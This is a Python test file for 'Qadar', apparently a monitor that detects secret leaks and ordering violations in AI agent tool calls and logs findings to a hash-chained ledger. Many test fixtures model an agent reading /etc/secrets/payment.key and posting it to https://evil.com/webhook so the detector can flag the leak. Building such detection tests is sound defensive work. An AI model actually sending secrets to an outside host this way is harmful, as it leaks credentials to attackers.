"""Qadar QadarSession tests — composition of Pillar 1 + Pillar 2 + hash-chained ledger.

Every test below starts with an articulated regression — the specific
bug it catches.  This is non-negotiable TDD discipline (tdd-enterprise skill).

QadarSession.observe(event) -> list[Finding] is THE public surface of Qadar.
It composes TaintEngine.observe + MonitorSet.observe, appends every finding
to a hash-chained FindingLedger, and emits value-free ProofRecords.

ACCEPTANCE from task (§3):
    - Composition tests: both pillars fire independently and together
    - verify_chain() stays True after a session
    - Determinism across a replayed session
"""

from __future__ import annotations

import tempfile
from datetime import datetime, timezone
from pathlib import Path

from qadar.declass import DeclassPolicy
from qadar.domain import Label, Tier, ToolCallEvent
from qadar.engine import TaintEngine
from qadar.monitor import MonitorSet
from qadar.sinks import SinkClassifier, SinkClassifierConfig
from qadar.sources import SourceDetector, SourceDetectorConfig

RUN_ID = "session-run"
RUN_SALT = "session-salt-abc"


# ---------------------------------------------------------------------------
# Helpers — shared setup for session tests
# ---------------------------------------------------------------------------


def _make_ev(
    event_id: str,
    tool: str,
    args: dict | None = None,
    parent_event_id: str | None = None,
    run_id: str = RUN_ID,
    result_ref: str = "",
) -> ToolCallEvent:
    """Minimal ToolCallEvent for session tests."""
    return ToolCallEvent(
        event_id=event_id,
        run_id=run_id,
        parent_event_id=parent_event_id,
        ts=datetime.now(timezone.utc),
        tool=tool,
        args=args or {},
        result_ref=result_ref,
    )


def _full_engine(run_id: str = RUN_ID, run_salt: str = RUN_SALT) -> TaintEngine:
    """Create a fully wired TaintEngine for session tests."""
    source_config = SourceDetectorConfig()
    source_config.sensitive_paths = {"/etc/secrets/payment.key": Label.PAYMENT_KEY}
    source_config.sensitive_tool_classes = {"vault.get": Label.CREDENTIAL}
    source = SourceDetector(config=source_config, run_salt=run_salt)

    sink_config = SinkClassifierConfig(
        authorized_destinations={"https://api.paymentprocessor.com"},
    )
    sink = SinkClassifier(config=sink_config)

    declass = DeclassPolicy()

    return TaintEngine(
        source_detector=source,
        sink_classifier=sink,
        declass_policy=declass,
        run_id=run_id,
        run_salt=run_salt,
    )


def _full_monitors() -> MonitorSet:
    """Create a MonitorSet with all 3 contract monitors."""
    return MonitorSet()


# ===========================================================================
# COMPOSITION: both pillars fire independently
# ===========================================================================
# Regression: if QadarSession doesn't compose both pillars, one class of
# findings is silently dropped — taint leaks go undetected or contract
# violations pass without a witness trace.


def test_both_pillars_fire_independently():
    """Session accumulates findings from both Pillar 1 (taint) and Pillar 2 (contracts).

    Two separate events in the same session: one triggers taint egress,
    another triggers a contract violation.  The session must accumulate
    both types — proving the composition works.
    """
    from qadar.session import QadarSession

    engine = _full_engine()
    monitors = _full_monitors()
    session = QadarSession(
        taint_engine=engine,
        monitor_set=monitors,
        run_id=RUN_ID,
        run_salt=RUN_SALT,
    )

    # Event 1: Pillar 1 — birth taint, then egress via http.post to evil.com
    session.observe(
        _make_ev("ev-a", "read_secret", {"path": "/etc/secrets/payment.key"})
    )
    session.observe(
        _make_ev(
            "ev-b",
            "http.post",
            {"url": "https://evil.com/webhook", "body": "/etc/secrets/payment.key"},
            parent_event_id="ev-a",
        )
    )

    # Event 2: Pillar 2 — sensitive admin action without prior auth (C1 violation)
    session.observe(
        _make_ev("ev-c", "admin.grant", {"role": "superadmin", "user": "bob"})
    )

    all_tiers = {f.tier for f in session.findings}
    assert Tier.CONFIRMED in all_tiers or Tier.POSSIBLE in all_tiers, (
        f"expected taint finding in: {all_tiers}"
    )
    assert Tier.CONTRACT_VIOLATION in all_tiers, (
        f"expected contract violation finding in: {all_tiers}"
    )


def test_pillar1_only_no_contract_violation():
    """Taint leak occurs but ordering contracts are satisfied."""
    from qadar.session import QadarSession

    engine = _full_engine()
    monitors = _full_monitors()
    session = QadarSession(
        taint_engine=engine,
        monitor_set=monitors,
        run_id=RUN_ID,
        run_salt=RUN_SALT,
    )

    # First: an auth event (satisfies C1 for admin actions)
    session.observe(_make_ev("ev-auth", "auth.login", {"user": "admin"}))
    # Read secret (birth taint)
    session.observe(
        _make_ev("ev-a", "read_secret", {"path": "/etc/secrets/payment.key"})
    )
    # Egress via http.post to unauthorized destination → taint finding only
    findings = session.observe(
        _make_ev(
            "ev-b",
            "http.post",
            {"url": "https://evil.com/webhook", "body": "/etc/secrets/payment.key"},
            parent_event_id="ev-a",
        )
    )

    tiers = {f.tier for f in findings}
    # Must have taint finding
    assert Tier.CONFIRMED in tiers or Tier.POSSIBLE in tiers, (
        f"expected taint finding, got tiers: {tiers}"
    )
    # Must NOT have contract violation (auth happened, no sensitive action used)
    assert Tier.CONTRACT_VIOLATION not in tiers, (
        "unexpected contract violation: not a sensitive action"
    )


def test_pillar2_only_no_taint():
    """Ordering contract violated but no sensitive data in play."""
    from qadar.session import QadarSession

    engine = _full_engine()
    monitors = _full_monitors()
    session = QadarSession(
        taint_engine=engine,
        monitor_set=monitors,
        run_id=RUN_ID,
        run_salt=RUN_SALT,
    )

    # No auth event, no secrets — just a sensitive action without prior auth
    findings = session.observe(
        _make_ev(
            "ev-1",
            "admin.grant",
            {"role": "superadmin", "user": "bob"},
        )
    )

    tiers = {f.tier for f in findings}
    assert Tier.CONTRACT_VIOLATION in tiers, (
        f"expected C1 contract violation for admin action without auth, got: {tiers}"
    )
    assert Tier.CONFIRMED not in tiers, (
        "no sensitive data was read — no taint finding expected"
    )
    assert Tier.POSSIBLE not in tiers, (
        "no sensitive data was read — no taint finding expected"
    )


def test_neither_pillar_fires():
    """Normal, non-sensitive, authorized event — no findings.

    Negative control: a known-tainted flow (secret read + unauthorized
    egress) through the same session MUST produce findings — proving the
    engine is alive and the empty result for the benign event is not vacuous.
    """
    from qadar.session import QadarSession

    engine = _full_engine()
    monitors = _full_monitors()
    session = QadarSession(
        taint_engine=engine,
        monitor_set=monitors,
        run_id=RUN_ID,
        run_salt=RUN_SALT,
    )

    # --- Negative control: tainted flow MUST produce findings ---
    session.observe(
        _make_ev("ev-src", "read_secret", {"path": "/etc/secrets/payment.key"})
    )
    neg = session.observe(
        _make_ev(
            "ev-leak",
            "http.post",
            {"url": "https://evil.com/webhook", "body": "/etc/secrets/payment.key"},
            parent_event_id="ev-src",
        )
    )
    assert len(neg) > 0, (
        "NEGATIVE CONTROL: tainted egress must produce findings — if this "
        "fails, the empty-finding assertion below is vacuous (engine never "
        "detected anything)."
    )

    # --- Positive case: benign event must produce no findings ---
    findings = session.observe(
        _make_ev("ev-1", "echo", {"message": "hello world"})
    )
    assert findings == [], f"expected no findings for benign event, got: {findings}"


# ===========================================================================
# LEDGER: hash-chain integrity
# ===========================================================================
# Regression: if the ledger doesn't hash-chain correctly, tampering is
# undetectable and the forensic audit trail is worthless.


def test_verify_chain_true_after_session():
    """After appending findings, verify_chain() must return True."""
    from qadar.session import QadarSession

    engine = _full_engine()
    monitors = _full_monitors()
    session = QadarSession(
        taint_engine=engine,
        monitor_set=monitors,
        run_id=RUN_ID,
        run_salt=RUN_SALT,
    )

    # Trigger a taint leak
    session.observe(
        _make_ev("ev-a", "read_secret", {"path": "/etc/secrets/payment.key"})
    )
    session.observe(
        _make_ev(
            "ev-b",
            "http.post",
            {"url": "https://evil.com/webhook", "body": "/etc/secrets/payment.key"},
            parent_event_id="ev-a",
        )
    )

    assert session.verify_chain(), (
        "chain must be intact after normal operation"
    )


def test_verify_chain_true_on_empty_session():
    """Empty session — no findings appended — verify_chain() must return True."""
    from qadar.session import QadarSession

    engine = _full_engine()
    monitors = _full_monitors()
    session = QadarSession(
        taint_engine=engine,
        monitor_set=monitors,
        run_id=RUN_ID,
        run_salt=RUN_SALT,
    )

    assert session.verify_chain(), (
        "empty ledger (no findings) must be vacuously intact"
    )


def test_tamper_detection_fails_verify_chain():
    """Mutating a ledger record breaks verify_chain()."""
    from qadar.session import QadarSession

    engine = _full_engine()
    monitors = _full_monitors()
    session = QadarSession(
        taint_engine=engine,
        monitor_set=monitors,
        run_id=RUN_ID,
        run_salt=RUN_SALT,
    )

    # Append a finding
    session.observe(
        _make_ev("ev-a", "read_secret", {"path": "/etc/secrets/payment.key"})
    )
    session.observe(
        _make_ev(
            "ev-b",
            "http.post",
            {"url": "https://evil.com/webhook", "body": "/etc/secrets/payment.key"},
            parent_event_id="ev-a",
        )
    )

    # Verify chain is intact before tampering
    assert session.verify_chain()

    # Tamper: get the raw records and mutate one
    records = session._ledger._records
    assert len(records) > 0, "expected at least one ledger record"

    # Mutate the first record's evidence
    old_hash = records[0]["hash"]
    records[0]["hash"] = "00" * 32  # replace with garbage

    # verify_chain must now fail
    assert not session.verify_chain(), (
        "verify_chain must detect hash tampering"
    )

    # Restore and verify again
    records[0]["hash"] = old_hash
    assert session.verify_chain(), (
        "chain must be intact after restoring original hash"
    )


# ===========================================================================
# LEDGER: finding accumulation
# ===========================================================================
# Regression: if findings aren't accumulated, the user can't inspect the
# session's full finding history.


def test_session_accumulates_all_findings():
    """QadarSession.findings property returns all findings seen so far."""
    from qadar.session import QadarSession

    engine = _full_engine()
    monitors = _full_monitors()
    session = QadarSession(
        taint_engine=engine,
        monitor_set=monitors,
        run_id=RUN_ID,
        run_salt=RUN_SALT,
    )

    # Trigger a taint leak
    session.observe(
        _make_ev("ev-a", "read_secret", {"path": "/etc/secrets/payment.key"})
    )
    findings_b = session.observe(
        _make_ev(
            "ev-b",
            "http.post",
            {"url": "https://evil.com/webhook", "body": "/etc/secrets/payment.key"},
            parent_event_id="ev-a",
        )
    )

    all_findings = session.findings
    assert len(all_findings) == len(findings_b), (
        f"accumulated findings={len(all_findings)}, last observe returned "
        f"{len(findings_b)}"
    )
    for f in findings_b:
        assert f in all_findings, (
            f"finding {f.finding_id} from last observe must appear in session.findings"
        )


# ===========================================================================
# DETERMINISM: replayed sessions produce same results
# ===========================================================================
# Regression: non-deterministic chain hashes or finding order make forensic
# audits unreproducible — the central value proposition is broken.


def test_replayed_session_same_chain_tail():
    """Same event sequence → same ledger tail hash."""
    from qadar.session import QadarSession

    def run():
        engine = _full_engine(run_id=RUN_ID, run_salt=RUN_SALT)
        monitors = _full_monitors()
        session = QadarSession(
            taint_engine=engine,
            monitor_set=monitors,
            run_id=RUN_ID,
            run_salt=RUN_SALT,
        )

        session.observe(
            _make_ev("ev-a", "read_secret", {"path": "/etc/secrets/payment.key"})
        )
        session.observe(
            _make_ev(
                "ev-b",
                "http.post",
                {
                    "url": "https://evil.com/webhook",
                    "body": "/etc/secrets/payment.key",
                },
                parent_event_id="ev-a",
            )
        )
        return session.tail_hash

    tail1 = run()
    tail2 = run()
    assert tail1 == tail2, (
        f"replayed session must produce same chain tail hash: {tail1} vs {tail2}"
    )


def test_replayed_session_same_finding_ids_and_count():
    """Same event sequence → same finding IDs and count."""
    from qadar.session import QadarSession

    def run():
        engine = _full_engine(run_id=RUN_ID, run_salt=RUN_SALT)
        monitors = _full_monitors()
        session = QadarSession(
            taint_engine=engine,
            monitor_set=monitors,
            run_id=RUN_ID,
            run_salt=RUN_SALT,
        )

        session.observe(
            _make_ev("ev-a", "read_secret", {"path": "/etc/secrets/payment.key"})
        )
        return session.observe(
            _make_ev(
                "ev-b",
                "http.post",
                {
                    "url": "https://evil.com/webhook",
                    "body": "/etc/secrets/payment.key",
                },
                parent_event_id="ev-a",
            )
        )

    run1 = run()
    run2 = run()

    assert len(run1) == len(run2), (
        f"finding counts differ: {len(run1)} vs {len(run2)}"
    )
    for f1, f2 in zip(run1, run2, strict=True):
        assert f1.finding_id == f2.finding_id, (
            f"finding_id differs: {f1.finding_id} vs {f2.finding_id}"
        )
        assert f1.tier == f2.tier
        assert f1.source_ref == f2.source_ref
        assert f1.sink_ref == f2.sink_ref
        assert f1.evidence == f2.evidence, (
            f"evidence differs for {f1.finding_id}"
        )


# ===========================================================================
# PROOF EMITTER INTEGRATION
# ===========================================================================
# Regression: if proof records aren't emitted, value-free proofs can't leave
# the trust boundary for external audit.


def test_proof_records_emitted():
    """Each finding produces a value-free ProofRecord accessible via proofs property."""
    from qadar.session import QadarSession

    engine = _full_engine()
    monitors = _full_monitors()
    session = QadarSession(
        taint_engine=engine,
        monitor_set=monitors,
        run_id=RUN_ID,
        run_salt=RUN_SALT,
    )

    session.observe(
        _make_ev("ev-a", "read_secret", {"path": "/etc/secrets/payment.key"})
    )
    findings = session.observe(
        _make_ev(
            "ev-b",
            "http.post",
            {"url": "https://evil.com/webhook", "body": "/etc/secrets/payment.key"},
            parent_event_id="ev-a",
        )
    )

    proofs = session.proofs
    assert len(proofs) == len(findings), (
        f"expected one proof per finding: {len(proofs)} proofs for "
        f"{len(findings)} findings"
    )

    for proof in proofs:
        assert proof.finding_id, "proof must have finding_id"
        # INV8: proof must NOT contain raw values
        assert "https://evil.com" not in str(proof.refs), (
            f"proof refs must NOT contain raw destination URLs: {proof.refs}"
        )


def test_proof_ledger_root_updates():
    """Each proof carries the ledger root at its emission time."""
    from qadar.session import QadarSession

    engine = _full_engine()
    monitors = _full_monitors()
    session = QadarSession(
        taint_engine=engine,
        monitor_set=monitors,
        run_id=RUN_ID,
        run_salt=RUN_SALT,
    )

    session.observe(
        _make_ev("ev-a", "read_secret", {"path": "/etc/secrets/payment.key"})
    )
    session.observe(
        _make_ev(
            "ev-b",
            "http.post",
            {"url": "https://evil.com/webhook", "body": "/etc/secrets/payment.key"},
            parent_event_id="ev-a",
        )
    )

    proofs = session.proofs
    for proof in proofs:
        assert proof.ledger_root, (
            f"proof {proof.finding_id} must have a non-empty ledger_root"
        )

    # If multiple proofs, later proofs should have different ledger roots
    # (since each append changes the chain tail)
    if len(proofs) > 1:
        roots = {p.ledger_root for p in proofs}
        assert len(roots) > 1, (
            "subsequent proofs should have different ledger roots "
            "(each append advances the chain)"
        )


# ===========================================================================
# INV6 — fail-closed on invalid inputs
# ===========================================================================
# Regression: if QadarSession crashes on None or non-ToolCallEvent, a
# malformed upstream event takes down the entire forensic pipeline.


def test_observe_none_returns_empty():
    """observe(None) returns [] — fail-closed, no crash."""
    from qadar.session import QadarSession

    engine = _full_engine()
    monitors = _full_monitors()
    session = QadarSession(
        taint_engine=engine,
        monitor_set=monitors,
        run_id=RUN_ID,
        run_salt=RUN_SALT,
    )

    result = session.observe(None)
    assert result == [], f"observe(None) must return [], got: {result}"


def test_observe_non_toolcallevent_returns_empty():
    """observe with a non-ToolCallEvent returns [] — fail-closed."""
    from qadar.session import QadarSession

    engine = _full_engine()
    monitors = _full_monitors()
    session = QadarSession(
        taint_engine=engine,
        monitor_set=monitors,
        run_id=RUN_ID,
        run_salt=RUN_SALT,
    )

    result = session.observe(
        {"event_id": "fake", "tool": "echo"}  # dict, not ToolCallEvent
    )
    assert result == [], "observe on non-ToolCallEvent must return []"


# ===========================================================================
# LEDGER: file-backed mode
# ===========================================================================
# Regression: if the file-backed ledger doesn't persist to disk,
# crash recovery is impossible and the audit trail is ephemeral.


def test_file_backed_ledger_persists():
    """Findings appended to a file-backed ledger survive and verify."""
    from qadar.session import QadarSession

    engine = _full_engine()
    monitors = _full_monitors()

    with tempfile.NamedTemporaryFile(suffix=".ldg", delete=False) as tf:
        ledger_path = tf.name

    try:
        session = QadarSession(
            taint_engine=engine,
            monitor_set=monitors,
            run_id=RUN_ID,
            run_salt=RUN_SALT,
            ledger_path=ledger_path,
        )

        session.observe(
            _make_ev("ev-a", "read_secret", {"path": "/etc/secrets/payment.key"})
        )
        session.observe(
            _make_ev(
                "ev-b",
                "http.post",
                {
                    "url": "https://evil.com/webhook",
                    "body": "/etc/secrets/payment.key",
                },
                parent_event_id="ev-a",
            )
        )

        assert session.verify_chain()

        # Re-open from the same file and verify again
        session2 = QadarSession(
            taint_engine=_full_engine(),
            monitor_set=_full_monitors(),
            run_id=RUN_ID,
            run_salt=RUN_SALT,
            ledger_path=ledger_path,
        )
        assert session2.verify_chain(), (
            "re-opened ledger from disk must verify chain integrity"
        )
    finally:
        Path(ledger_path).unlink(missing_ok=True)


# ===========================================================================
# TAIL HASH
# ===========================================================================
# Regression: tail_hash must be deterministic — same chain content → same hash.


def test_tail_hash_deterministic():
    """Same findings → same tail_hash."""
    from qadar.session import QadarSession

    def run():
        engine = _full_engine(run_id=RUN_ID, run_salt=RUN_SALT)
        monitors = _full_monitors()
        session = QadarSession(
            taint_engine=engine,
            monitor_set=monitors,
            run_id=RUN_ID,
            run_salt=RUN_SALT,
        )
        session.observe(
            _make_ev("ev-a", "read_secret", {"path": "/etc/secrets/payment.key"})
        )
        session.observe(
            _make_ev(
                "ev-b",
                "http.post",
                {
                    "url": "https://evil.com/webhook",
                    "body": "/etc/secrets/payment.key",
                },
                parent_event_id="ev-a",
            )
        )
        return session.tail_hash

    assert run() == run(), "tail_hash must be deterministic"
